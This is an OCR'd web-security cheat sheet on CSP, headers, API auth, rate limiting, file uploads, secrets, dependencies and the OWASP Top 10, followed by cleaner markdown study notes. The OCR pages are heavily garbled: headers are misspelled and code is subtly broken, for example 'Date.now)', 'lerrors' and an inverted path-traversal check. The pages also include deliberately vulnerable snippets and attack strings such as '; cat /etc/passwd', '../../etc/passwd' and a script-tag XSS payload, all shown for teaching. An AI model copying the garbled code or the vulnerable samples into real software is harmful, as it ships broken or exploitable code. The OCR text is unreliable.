(from HTTP header against the allowed sources on. the policy style-sre ‘self’ 'unsafe-inline’ ;
or <meta> tag) img-sre ‘self’ data:;
connect-src ‘self’ https://api.example.com;
© Common CSP Directives SS
nT | Different Ways to Set CSP '
a on Peserpee -- Essiaple Nobis 1. Using HTTP Header (Recommended)
tee paces be = ; [ Content-Security-Policy:
script-sre Allowed sources for JavaScript self’ https://cdn.example.com default-sre. ‘self’:
style-src Allowed sources for CSS ‘self’ ‘unsafe-inline’ script-src ‘self’ https://cdn.example.com;
img-sre Allowed sources for images ‘self’ data: https:/ /images.example.com 2. Using <meta> taq (Less secure)
connect-sre Allowed sources for fetch, XHR, WebSocket | ‘self’ https://api.example.com <meta http-equiv="Content-Security-Policy"
font=sre Allowed sources for fonts ‘self’ https://fonts.example.com content="default-sre ‘self;
frame-sre Allowed sources for iframes ‘self’ https://trusted-site.com script-src_ ‘self’ https://cdn.example.com;">
object-src Allowed sources for plugins (e.g. Flash) | ‘none’ _ S
-Onl Testi
base-uri | Allowed base URL for relative links | ‘self Report-Only Mode (Testing)
- — ——- - Content -Security-Policy-Report-Only:
form-action | Allowed URL for form submissions self’ https://api.example.com defaillsre tecltes
codedasul OF script-sre ‘self’ https://cdn.example.com;
a report-uri /csp-report;

 

e Other Important Security Headers

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

features (camera, geolocation, etc.)

Header i Example Value Purpose
X-Frame-Options Controls whether the page can be X-Frame-Options: SAMEORIGIN Prevents clickjacking attacks
embedded in a frame, iframe or object ters
X-Content-Type-Options | Prevents MIME type sniffing X-Content-Type-Options: nosniff a he are served with correct
content type
Referrer-Policy Controls what referrer information Referrer-Policy: strict-origin-when-cross-origin Protects sensitive URL information
is sent with requests
Strict-Transport-Security | Forces the browser to use HTTPS Strict-Transport-Security: max-age=31536000; | Prevents downgrade attacks (HTTP > HTTPS)
(HSTS) includeSubDomains
Permissions-Policy Controls access to powerful browser Permissions-Policy: camera=()), microphone=() Restricts use of dangerous browser features

 

Cross-Origin-Resource-Policy

Blocks other origins from loading

Cross-Origin-Resource-Policy: same-origin

Prevents data leakage via cross-origin requests

 

 

 

 

 

(CORP) your resources

Cross-Origin-Embedder-Policy | Requires all cross-origin resources the epee ma Helps in advanced security isolation (e.g.
(COEP) ty be Welisty allied Cross-Origin-Embedder-Policy: require-corp for SharedArrayBufer)
Cross-Origin-Opener-Policy | Separates browsing contexts Cross-Origin-Opener-Policy: same-origin Prevents certain cross-origin attacks
(COOP) (e.g. Spectre)

 

 

 

 

const express = require(’ express’);
const helmet = require(‘helmet');
const app = express();

app.use( helmet ({
contentSecurityPolicy: {
directives: {
defaultSrc: ["'self*],
scriptSre: ["'self’”, *https://cdn.example.com’ J,
styleSre: ["'self’", ‘‘unsafe-inline’"],
imgSrc: ["'self"", ‘data:’],

}
}));

e Example: Set Security Headers in Express (Node.js) @ Example: Security Headers in Nginx

e Key Takeaways

 

add_header Content-Security-Policy "default-src
‘self'; script-sre ‘self’ https://cdn.example.com";

add_header X-Frame-Options "SAMEORIGIN’;
add header X-Content-Type-Options “nosnifF;

add_header Referrer-Policy "strict -origin-when-cross~

origin’;

add_header Strict-Transport-Security “max-age=31536000;

includeSubDomains” ;

add_header Permissions-Policy “camera=(), microphone=()";

(1 Use CSP to prevent XSS attacks

1 Allow only trusted sources

C1 Set important security headers
like X-Frame-Options, nosniff,
Referrer-Policy, HSTS

0 Use CSP Report-Only mode

before enforcing

Keep headers updated and test

regularly

Combine with other securiti

secure cookies)

[ay [a

 

 

°— Page 10 —e

<!-- page 12 -->
11. API Security + Rate Limiting

 

 

 

 

—— 1}
What is API Security ? e Why is API Security Important ?

API Security refers to the set of practices, techniques @ APIs are often exposed to the internet

and controls used to protect APIs from unauthorized @ They handle sensitive data (user info, payments, etc.)
access, attacks and misuse. It ensures that only e APIs can be abused (data theft, spam, DoS attacks)
valid and trusted users can access the API and the @ Helps maintain confidentiality, integrity and availability
data remains safe and secure. of data

e Prevents unauthorized access and misuse of resources

How API Security Works ? (High Level Flow)

Client = Authentication os Authorization = Validation ee! fe ae
(Sends Request) (API key / OAuth 2.0) (Check Permissions) (Input + Rate Limit) rotec ee

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

Authentication for APIs e Authorization for APIs
Verifies who is making the request. Checks what the authenticated user can do.
Method Description Use Case Method Description Example
API Key Simple key passed in header | Public APIs, | | RBAC Permissions based on roles admin, user, editor
fea en ae as ses ABAC Permissions based on attributes department = sales
OAuth 2.0 | Token based authentication User authentication
(df with access tokens (3rd party apps) | | Scope based | Permissions based on token scopes | read, write, delete
JWT Signed token with user info Stateless APIs | 2)
Basic Auth | Username and password Internal / low security Resource based | Access control on specific resources | user can access
(encoded) use cases | only their own data
API Keys e OAuth 2.0 (Authorization Framework)
A simple way to authenticate requests using a unique key. Used to give limited access to user resources

 

Hee WEENOULE = SITOPL swords.

Example (Node.js - Express ) a

: : lel tie User 2. Authorization 3. Client uses 4. Token can

app.get('/api/data', (req, res) => { ft oi Server issues token to access be refreshed
const apiKey = req.headers[ 'x-api-key’ ]; Access Token protected API using Refresh Token

if (apiKey !== process. env. API_KEY)
return res.status(401). json({ message: ‘Invalid API Key’ }); | | OAuth 2.0 Grant Types

 

 

 

 

 

 

 

 

 

 

 

 

} Grant T Deaton Use Case

| os data: ‘Secret Data’ }); Niageate Most secure, uses auth code + token | Web apps (with backend)

lene Client Credentials | No user interaction, app to app Server to server APIs
Implicit (Deprecated) | Direct token (less secure) Legacy SPAs (not recommended)
Refresh Token Get new access token after expiry Long lived sessions

Input Validation “eee Rate Limiting (Throttli

Always validate and sanitize user input to prevent attacks Limits the number of requests a client can make

like SQL Injection, XSS, etc. | in a given time period to prevent abuse and DoS attacks.

 

 

[ Ex Node.js - Express) |

const { body, validationResult } = require( 'express-validator’);

| [ Example (Node.js - Express with express-rate-limit) |

app. post(‘/api/user’, | | const rateLimit = require('express-rate-limit’);
body(“email').isEmail().withMessage(’' Invalid email’), | const limiter = rateLimit({
body(‘name').isLength({ min: 2 }).withMessage('Name too short’), windowMs: 15 * 60 * 1000, // 15 minutes
(req, res) => { | max: 100, // \imit each IP to 100 requests

const errors = validationResult(req.);
if (lerrors.isEmpty()) {

return res. status(400).json({ errors: errors. array() }); });

| | app.use('/api/', limiter);

| message: Too many requests, please try again later’

 

// proceed with valid data
);

 

 

 

 

 

 

 

 

 

 

 

 

 

Common API Security Threats e Best Practices
— Use HTTPS for all API communication
Threat O1_ Validate ond sanitize all inputs
API Key Exposure Leaked keys in client side code or public repos O Use strong authentication (OAuth 2.0 / API keys)
Broken Authentication Weak or missing authentication 5 ai i oe suthor zaties (RBAC / ABAC)
- - rate limiting and throttlin
i Excessive Data Exposure Returning more data than needed Oo Relien fininall a 4 tae
Injection Attacks —_—_ SQL Injection, NoSQL Injection, XSS (OO Use secure and short-lived tokens
| Broken Object Level Authorization | Accessing other users’ resources (IDOR) 1 Log and monitor API an : / i.
Rate Limit Bypass Abusing APIs with high number of requests 1 Handle errors securely (avoid leaking sensitive info)
- - - O1 Keep API keys and secrets out of client-side code
DDoS Attacks Overwhelming the API with traffic o Version your APIs and deprecate old versions securely

Key Takeaways

e@ APIs need proper authentication and authorization
@ Use OAuth 2.0 for secure third-party access Follow the principle of least privilege
© Always validate input and implement rate limiting Combine multiple security measures for better protection

.— Page 11 —e

Protect API keys and tokens
Monitor and log API activity

<!-- page 13 -->
12. File Upload + Path Traversal Security

 

 

—e
What is File Upload Security ?

File upload security is the practice of validating and
safely handling files uploaded by users to prevent
malicious files, unauthorized access and attacks like
path traversal, remote code execution, etc.

File Upload Flow (Secure

 

it is Important ?

e@ Attackers can upload malicious files (e.g. web shells, executable
files, scripts).

Can lead to server compromise, data breach or RCE.

e@ Prevents unauthorized file access and directory traversal.

@ Ensures only safe and valid files are stored and served.

eee ere rer entereineeeiaser

Unsafe Flow (Risk)

 

 

( User selects
file to upload

 

Validate file ae Generate safe
r4 (type, size, content) filename (unique)

File Validation Techniques

zl

Store file in
safe directory

ES Serve file securely ) User uploads file

(with proper headers)

| File saved directly
without validation

 

 

 

 

 

 

 

 

 

 

 

 

 

Check Description Example / Allowed Values

File Type (Extension) | Allow only specific extensions jpg. -prg, -pdf, docx (block php, .exe, sh) Attacker uploads
Validate actual file content ti 3 he eas malicious file

MIME Type (ilps exten) ype image/jpeg, image/png, application/pdf a. shell hp)

File Size Set maximum allowed size eg. max 5 MB

Content Validation Check file signature / magic bytes Verify real file type using libraries i

Filename Sanitization | Remove special characters, use unique name | UUID or timestamp

Virus / Malware Scan | Scan file with antivirus engine e.g. ClamAV (optional but recommended)

 

What is Path Traversal ?

Path traversal is an attack where an attacker
manipulates the file path (using ../) to access
files and directories outside the intended directory.

c edsoul_

Example: Secure File Upload (Node.js - Express)

 

const ekpress = require( express );
const multer = require(°multer’);
const path = require(‘path');
const storage = multer.diskStorage( {
destination: (req, file, cb) => ¢
cb(null, ‘uploads/");

gens (req, file, cb) => {
const unigueName = Date.now) + '-’
cb(rull, uniqueName);

});
const upload = multer({
storage,
fileFilter: (req, file, a => {
const allowedTypes = ‘ima e/jpeq’, ‘image/png’, ‘application/pdf'];
if (allowedTypes includes Ale. mimelupe)) cb(null, true);
else cb(new Error(‘Invalid file type’));

+ file.originalname.replace(/["a-2A-Z0-9.]/q,");

, ‘limits: { fileSize: 5 * 1024 + 1024 } // 5 MB

 

app.post('/upload’, upload.single(‘file’), (req, res) => {
ae uplocied auceesetilly’: :

Safe File Storage Practices

Store uploaded files outside the web root (not directly accessible).
Use unique filenames (UID / timestamp).

Set proper file permissions (read only).

Do not execute uploaded files.

Serve files with correct Content-Type headers.

Use signed URLs or authorization checks for file access.

Use malware scanning for high risk environments.

Consider using cloud storage (e.g. AWS S3) with restricted access.

Key Takeaways

@ Always validate file type, size and content.
@ Never trust user input (extension or filename).
°
°

o
o
o
oO
o
o
o
o

Store files in a safe directory with restricted permissions.

Prevent path traversal using path normalization and validation.

 

© Prevention of Path Traversal
Validate and sanitize file paths
Use a fixed base directory
Reject paths containing / or ..\
Use path normalization (e.g. path.resolve())
Avoid using user input directly in file paths
Check canonical path is inside allowed directory

ooooo0ogo

¢ Common Vulnerable Example

 

 

| app.get(" /download’, (req, res) => {

Attacker can use
const filePath = req.query.file; ../.../ete/ passwd
res. sendFile(path.join(__dirname, ‘files’, filePath)); || to access sensitive

}); files.

L
Secure Example (Path Traversal Protection)

const baseDir = path.resolve(__dirname, ‘files’);
app.get('/download’, (req, res) => {
const requestedPath = path.normalize(req.query. file);
const safePath = path.resolve(baseDir, requestedPath);

if (‘safePath startswith(baseDir)) {
return res.status(403).send(‘Access Denied’);

 

 

 

res.sendFile(safePath);
);

 

 

 

Important HTTP Headers for File Upload/Download

Header
Content-Type

 

 

Purpose
| Con _Set correct MIME type (eg. image/jpeg)
Re ene) err
X-Content-Type-Options nosniff (prevents MIME type sniffing)
| Content-Secrty-Policy | Restrict execution of uploaded fies (eg. no scrips) |
X-Frame-Options = |_ Prevent file from being embedded in a frame

 Cache-Control | Control caching ‘of sensitive files

 

 

 

 

 

 

 

 

 

Use proper security headers when serving files.
Consider antivirus scanning for uploaded files.
Follow the principle of least privilege.

Monitor and log file upload activity.

o— Page 12 —e

<!-- page 14 -->
13. Secrets + Environment Variable Security

 

 

What are Secrets ?

Secrets are sensitive pieces of information like API keys, database
credentials, tokens and private keys that are used by applications
to access external services. These should never be hardcoded in
code and must be stored securely.

Examples of Secrets

@ API keys (OpenAT, Stripe, AWS, etc.)
Database credentials (username, password, URI)
JWT secret keys

OAuth client secret

Private keys and certificates

Third party service tokens

Encryption keys

 

(
|
|
|
(

 

How to Use Environment Variables ?

 

e@ What are Environment Variables (.env) ?

Environment variables are key value pairs used to store
configuration and secrets outside the code. They keep sensitive
data separate from the codebase and can be different for

development, testing and production environments.

Why is it Important 2

Prevents unauthorized access to sensitive systems
Avoids accidental leaks in public repositories

Helps maintain security in different environments
Reduces the risk of data breaches and account takeover
Follow compliance and security best practices

 

 

cr

cenv File Example (Node.js)

 

Access them Use secure
in application

(process.env)

Store secrets
in .env file
(for local dev))

— >

(for production)

secret managers |—>

PORT=3000
DB_URI= mongodb: //ocalhost:27017 /mydb
JWT_SECRET=your_jwt_secret_here

I

|

Rotate secrets | |
regularly
| OPENAT_API_KEY=sk—xxxxxaocxxxstxxxxx

 

| STRIPE_SECRET_KEY=sk_test_xxxxxxexxxxx

Si

© Common Mistakes

 

require( “dotenv’ ).config();

Use dotenv in
development.

In production,
const jwtSecret = process.env.JWI_SECRET;
const openaikey = process.env.0PENAI_API_KEY;

manager.

i
|
const dbUri = process.env.DB_URI;
'
'
|
i

 

Secret Managers (Production

Use a dedicated secret manager instead of .env in production.

@ proper secret

 

Hardcoding secrets in code

Committing .env file to Git

Using weak or easily quessable secrets

Sharing secrets in chat, email or screenshots

Using the same secret across multiple environments
Not rotating secrets regularly

Giving unnecessary access permissions
9 4 P

© Protecting API Keys in Frontend
Never expose secret API keys in frontend code. Use a backend

use

 

ooooo0oo0o0

 

 

proxy to call third party services.

 

 

 

 

 

 

 

 

 

 

Tool Description Use Case
AWS Secrets Manager | Managed service to store AWS applications Frontent. Request (no secret) Backend
a
| and. rotate secrets (React) (Node.js / Express)
Google Secret Manager Secure storage for sensitive data a GCP applications |
Azure Key Vault Store keys, secrets and certificates | Azure applications Calls API with
secret key (stored in .env)
HashiCorp Vault Open source secret management Multi cloud / on premise | ¥v
Vercel / Netlfy Ew | Bult in environment variable | Deploying web apps Third Party API
management | (OpenAI, Stripe, etc.)
Preventi Git Leaks e Rotati Secrets

Do not commit .env file. Add it to .gitignore.

-gitignore if you accidentally committed a secret |

node_modules/ | | @ Remove the secret from Git history |

sen (Q) Rotate the key immediately |
| |
\ |

 

Sr,

-env. local
© Use a new secret

-env.*
* Log @ Check for any unauthorized usage

Oe a Pe

est Practices e

Keep secrets outside the codebase

Use environment variables for different environments
Use a secret manager in production

Follow the principle of least privilege

Rotate secrets regularly

Scan repositories for accidental leaks

Monitor and alert on unusual secret usage

Key Takeaways

@ Never hardcode secrets in code.
@ Use .env for local development and secret managers for production.
© Prevent Git leaks and rotate secrets regularly,

oooo00o00

Regularly rotate secrets to reduce risk if a secret is leaked.
Revoke old |_| Generate |_| —»>| Restart
secret new secret deployment

Tools to Detect Secrets in Repositories

Update in

secret manager
and environment

 

 

 

 

 

 

 

 

 

 

 

 

Tool Description
GitHub Secret Scanning | Automatically detects and blocks leaked secrets
i a ea a
Gitleaks Scans code for sensitive information
detect~secrets (AWS) Pre commit tool to prevent secrets from being committed
Snyk Detects exposed secrets in open source and private repos
@ Keep API keys and credentials secure and monitor their usage.
© Follow the principle of least privilege.
@ Use tools to detect and prevent. accidental leaks.

o— Page 13 —e

<!-- page 15 -->
14. Dependency + Deployment Security

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 
   
   
 

   
 

   
   
 

 
    

 

 

 

 

What is Dependency Security ? e What is Deployment Security ?

Dependency security focuses on keeping third-party libraries Deployment security ensures that your application is deployed

and packages (like npm packages) safe from vulnerabilities, in a secure way on servers or cloud platforms. It includes

malicious code and supply-chain attacks. Modern applications secure configurations, container security (Docker), HTTPS,
depend on many external packages, so a vulnerability in any environment variables, access control and monitoring,

of them can compromise your application.

Why is it Important ? | Real World Example (Supply-Chain Attack) |
@ Most applications use many third-party dependencies In 2021, a malicious version of npm package “event-stream” |
@ A vulnerable package can give attackers full access compromised many applications. It stole environment variables
° Supply-chain attacks are increasing and credentials from developers and production servers. |
@ Insecure deployment can expose secrets and data \ }
@ Helps maintain integrity, availability and trust

Common Dependency Vulnerabilities © How to Check nom Vulnerabilities ?

Valneral ity ras Euan i npm audit to find known vulnerabilities.
ines CEs Vulnerabilities in package code lodashe 4.17.21 mpm audit # Check for vulnerabilities

Malicious. Pack P ak He pekciole ds ae om ane npm audit fix # Auto fix (safe)

Ee aos ae ae a Es npm audit fix --force  # Fix with breaking changes

ia SS ie a a al) age a
Unmaintained Packages | No longer updated, contains old bugs request (deprecated) ae ; = aa
Transitive Dependencies | Vulnerable package inside another package | via nested dependencies npm audit Built-in wnerablity scanner

| Sk | Fl li a)

How Supply-Chain Attacks Work ? ae ine eee

( Attacker Developer Malicious code Attacker gains OWASP Dependency-Check | Open source tool for dependency scanning
cae malicious cer the executes (e.g |_»| access rn re

targets direct ey or production
eet ait ete nrctdé cache eihcttinant

 

  

     

  
  

  
 

  
 
  

dedso

 

Best Practices for Dependency Security

oooo00o0o00

Use trusted ond well-maintained packages

Keep dependencies updated regularly

Run npm audit in CI/CD pipeline

Use exact versions (avoid unnecessary “ or ~)
Check package popularity and last tee date
Use lock files oleh lca)

Remove unused dependencies

Use tools like Snyk or Dependabot

Deployment Security Best Practices

 

oooooo0o0o0

Example: HTTPS Deployment with Nginx (Node. js)

Use HTTPS with valid SSL certificates

Store secrets using environment variables or secret managers
Use secure server configurations (disable unused services)
Keep server and dependencies updated

Use a reverse proxy (Nginx) for security and performance
Enable firewalls and restrict access (only necessary ports)
Use monitoring and logging (detect suspicious activity)

Use CI/CD with security checks (automated scans)

Use Nginx as a reverse proxy with SSL (Let's Encrypt).

 

server {

listen 443 ssl;

server_name example. com;

ssl_certificate /etc/letsencrypt/live/example. com/fullchain. pem;
ssl_certificate_key /etc/Lletsencrypt/live/example. com/privkey.pem;

location / {
proxy_pass http://localhost:3000;
proxy_set_header Host $host;
proxy_set_header X-Real-IP $remote_addr;

 

°— Page 14

% Docker Securit

Docker is widely used for deployment, but insecure Docker
configurations can lead to serious vulnerabilities.

 

 

 

 

 

 

 

|

 

Best Practice Description
Use official base images Use trusted images (e.g. node:20, python:3.11)
ead ead
Keep images minimal Use slim or alpine images
Scan images for vulnerabilities | Use docker scan or Trivy
Remove unnecessary files Use dockerignore to exclude sensitive files
Use multi-stage builds Reduce final image size and attack surface

 

 

Example: Secure Dockerfile (Node. js)

FROM node:20-alpine

WORKDIR /app

COPY package*.json ./

RUN npm ci --only=production
CORY sea

RUN adduser -D user
USER appuser me
EXPOSE 3000
CMD [“node”,

# install only production deps

# run as non-root user

"server.js’ ]

 

 

e Environment Variables in Deployment

 

Never hardcode secrets in code. Use environment variables or secret
managers (AWS Secrets Manager, GCP Secret Manager, etc.).
| Example (env

| DATABASE_URL =postgres://user:password@db:5432/app
JWT_SECRET =your_secret_here
APLKEY=your_api_key_here

 

 

e Key Takeaways

Keep dependencies updated and scan for vulnerabilities

Be aware of supply-chain attacks

Use secure Docker configurations

Deploy applications with HTTPS and proper security headers
Store secrets in environment variables or secret managers
Follow the principle of least priv

Combine multiple security practices for better protection

<!-- page 16 -->
15. OWASP Top 10 + Real-World Attacks + Interview Questions

What is OWASP Top 10 ?

e Why it is Important ?

 

 

OWASP Top 10 is a list of the most critical web application © Covers the most common and critical security risks
security risks based on real-world data. It highlights the @ Based on real-world incidents and data
most common vulnerabilities that attackers expo and @ Helps in secure design and development
helps developers build more secure applications. © Useful for interviews and practical scenarios
@ Reduces the risk of breaches ond data leakage
OWASP Top 10 (2021) - Overview
Vulnerability Description (Short) Real-World Example

 

Broken Access Control

| Cryptographic Failures
| Injection

Unauthorized access to resources
a Sensitive data not pro operly ‘protected
“Executing 1 malicious code via input

‘Accessing another user's data (IDOR)

Plain text passwords, weak encryption

SQL njection, NoSQL Injection

 

Insecure Design

Security not considered in design

Missing rate limits, insecure architecture

 

Security Misconfiguration
Vulnerable and Outdated Components

 

Identification and Authentication Failures

Default or incorrect configurations

Using vulnerable third-party lib libraries

Weak authentication and session management

Open S3 buckets, debug mode enabled

Outdated npm_ packages with CVEs
| Weak ‘passwords, no MFA

 

 

Software and Data Integrity Failures

Untrusted code or updates

Malicious updates, unsafe CI/CD

 

Security Logging and Monitoring Failures

Insufficient logging and alerting

No logs for failed login attempts

 

 

Server-Side Request Forgery (SSRF)

 

Server makes unintended external requests

 

 

Accessing internal metadata (AWS)

 

 

1. Broken Access Control (Example: IDOR)

 

2. Injection (Example: SQL Injection)

 

 

Vulnerable:

 

 

if (req.user.id !== req.params.id && !req.user.isAdmin) {
return res.status(403).send(‘Access Denied’);

app.get(’/user/:id’, (req, res) => { Attacker can |

const user = db.users.findByld(req.params.id); | change the D |

res. json(user); and access |
other user's data.

Fixed (Autharianton Cac): |

|

 

 

|
|
|
|
|

 

{ Vulnerable:
const query = SELECT * FROM users
WHERE email = 'S{req.body.email}’” ;

 

Attacker con
inject malicious

SQL through

 

Fixed (Use Parameterized Queries):

SELECT * FROM users
WHERE email = ?';

const query =

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

} | const [result] = await db.execute(query, [req.body.email]);
codedsoul_05 . '
Other Real-World Attack Examples roe e Security Checklist for Developers
: 1 Use parameterized queries to prevent injections
Ale Ear dapat 1 Validate and sanitize all user inputs
XSS (Cross-Stte Scripting) |_<script>alert(’ XSS})</script> Steal cookies, session hijack oO ear proper Aathentisal pelunind authorisation
CRF (Cros Sie Regist Farqey) Tricking victim to make a request | Perform unwanted actions Use HTTPS and secure headers
SSRF Access internal services Read internal metadata (AWS) 1 Keep dependencies updated (npm audit)
Command Injection ; cat /etc/passwd Execute server commands 11 Secure file uploads and validate file types
1 Use environment variables for secrets
Path Traversal .1,./ etc/passwd Access sensitive files C1 Implement rate limiting and logging
File Upload Attack Upload malicious php file Remote code execution 01 Follow the principle of least a
| Open Redirect | hp: //app.con redirect ure. com _ Phishing attacks 11 Regularly perform security testing (SAST, DAST)
Insecure Deserialization Tampered serialized object Remote code execution © Tools for Security Testin
Mass Assignment rolesadmin in request body Privilege escalation Tool Purpose
Supply-Chain. Attack Malicious npm package Compromise entire application | OWASP ZAP Web application vulnerability scanner
Burp Suite Interception ‘oxy and security testin
| qiBedderon ee ad
Nmap Network and port scanning
Common Interview Questions Sk Find vulnerabilities in dependencies
1 What is OWASP Top 10 and why is it important ? npm audit Check vulnerable npm packages
2 What is the difference between authentication and authorization ? Dependabot Automatic dependency updates (GitHub)
3 How do you prevent SQL injection ? TruffleHog Find leaked secrets in repositories
4 What is XSS and how can you prevent it ? | Metasploit Penetration testing framework
fe
6 _| How do you secure file uploads ? ® Key Takeaways
7 | What is a path. traversal attack and how to prevent it ? | © QWASP Top 10 covers the most critical web security risks
oe _| What is SSRF ? Give a real-world example. © Always validate and sanitize user input
9 | How do you manage secrets in a production environment ? @ Use secure authentication and authorization methods
10 | How do you check for vulnerable dependencies in a project ? © Keep dependencies and configurations updated
it What security headers do you use in your application ? © Use proper logging, monitoring and alerting
2 How do you implement rate limiting ? ©@ Follow security best practices and regular testing
e

Understand real-world attack scenarios to build secure applications

o-—- Page 15 —e

---

# Part 2 — Web security study notes

## Core principles

- **Never trust input**: anything from the browser (forms, URLs, headers, cookies, uploaded files) can be forged.
- **Defence in depth**: several layers, so one failure isn't fatal.
- **Least privilege**: every user, service and database account gets only the access it needs.
- **Secure by default**: deny unless explicitly allowed.

## HTTPS and TLS

HTTPS = HTTP over **TLS**. TLS gives:
- **Encryption** — eavesdroppers on the network can't read the traffic.
- **Integrity** — data can't be changed in transit unnoticed.
- **Authentication** — the certificate proves you're talking to the real server.

Add **HSTS** (`Strict-Transport-Security` header) so browsers always use HTTPS for your site, and mark cookies `Secure` so they're never sent over plain HTTP.

## Cross-site scripting (XSS)

An attacker gets their JavaScript to run in another user's browser on your site — it can then steal session data or act as the user.

| Type | How it happens |
| --- | --- |
| Stored | Malicious script saved in the database (e.g. a comment) and shown to every visitor |
| Reflected | Script in a URL parameter echoed back in the page |
| DOM-based | Front-end code writes untrusted data into the page (e.g. `element.innerHTML = location.hash`) |

Defences:
- **Escape output** for its context (HTML, attribute, JavaScript, URL). Frameworks like React escape by default — avoid bypasses such as `dangerouslySetInnerHTML` with untrusted data.
- Use `textContent` instead of `innerHTML` for plain text.
- Sanitise HTML when you must allow some (with a library like DOMPurify).
- **Content Security Policy** as a second layer.
- `HttpOnly` cookies so scripts can't read the session cookie.

## Cross-site request forgery (CSRF)

A malicious site makes the victim's browser send a request to your site; the browser attaches the victim's cookies automatically, so the request looks legitimate (e.g. "transfer money").

Defences:
- **`SameSite` cookies** (`Lax` or `Strict`) so cookies aren't sent on cross-site requests.
- **CSRF tokens**: a random value in the form that the attacker's site can't read or guess.
- Never change state with GET requests.
- APIs using `Authorization: Bearer` headers instead of cookies are not exposed to classic CSRF.

## SQL injection

Untrusted input is concatenated into SQL, so the input changes the query itself.

```javascript
// Vulnerable
db.query("SELECT * FROM users WHERE email = '" + email + "'");

// Safe: parameterised query
db.query("SELECT * FROM users WHERE email = $1", [email]);
```

Also: use ORMs carefully (raw queries can still be vulnerable), give the database user minimal permissions, and validate input types. The same idea applies to NoSQL injection and command injection.

## Authentication and passwords

- Store passwords with a slow, salted hashing algorithm: **bcrypt**, **scrypt** or **Argon2** — never plain text, never fast hashes like MD5/SHA-1.
- Rate-limit login attempts and consider lockouts or CAPTCHAs.
- Offer **multi-factor authentication**.
- Use generic error messages ("invalid email or password") so attackers can't discover which emails exist.
- Secure password reset: single-use, short-lived, random tokens.

## Sessions and JWT

| Server sessions | JWT (JSON Web Token) |
| --- | --- |
| Random session id in a cookie; data stored on the server | Signed token holding claims; server verifies the signature |
| Easy to revoke (delete the session) | Hard to revoke before expiry — keep lifetimes short, use refresh tokens |
| Needs shared session storage when scaled | Stateless |

For cookies: `HttpOnly`, `Secure`, `SameSite`. For JWT: always verify the signature and algorithm, check expiry, don't put secrets in the payload (it's only encoded, not encrypted).

## Authorisation

Authentication says who you are; **authorisation** decides what you can do. Check permissions **on the server for every request**. A classic bug is **IDOR** (insecure direct object reference): `/api/orders/1043` returns any user's order because the server only checks that you're logged in, not that the order is yours.

## CORS

The browser's **same-origin policy** blocks scripts from reading responses from other origins. **CORS** headers let a server relax this for specific origins. Allow only known front-end origins; never combine `Access-Control-Allow-Origin: *` with credentials. CORS is a browser rule — it doesn't protect your API from non-browser clients.

## Security headers and CSP

| Header | Purpose |
| --- | --- |
| `Content-Security-Policy` | Limits where scripts, styles, images can load from; blocks inline scripts |
| `Strict-Transport-Security` | Forces HTTPS |
| `X-Content-Type-Options: nosniff` | Stops the browser guessing file types |
| `X-Frame-Options` / CSP `frame-ancestors` | Prevents clickjacking by forbidding framing |
| `Referrer-Policy` | Controls how much URL info leaks to other sites |

## API security

- Authenticate every endpoint that isn't meant to be public.
- **Rate limiting** to slow brute force and abuse.
- Validate request bodies against a schema; reject unknown fields.
- Don't leak internal details (stack traces) in error messages.
- Pagination limits so one request can't dump the whole database.

## File uploads and path traversal

- Check file type by content, not just extension; limit size.
- Rename files on the server; never use the user's file name in a path — `../../etc/passwd` is **path traversal**.
- Store uploads outside the web root or in object storage, and serve them with a safe content type.

## Secrets management

- Never commit API keys or passwords to Git; use environment variables or a secrets manager.
- Keep `.env` in `.gitignore`.
- Rotate keys if they leak; scan repositories for secrets.
- Front-end code is public — anything in browser JavaScript is not a secret.

## Dependencies and deployment

- Keep libraries updated; run `npm audit` or a dependency scanner in CI.
- Use lock files for reproducible builds.
- Run containers as non-root, keep images small, close unused ports.
- Log security events (failed logins, permission errors) and monitor them.

## OWASP Top 10 (themes)

Broken access control, cryptographic failures, injection, insecure design, security misconfiguration, vulnerable/outdated components, identification and authentication failures, software and data integrity failures, security logging and monitoring failures, and server-side request forgery (SSRF — tricking the server into fetching internal URLs).
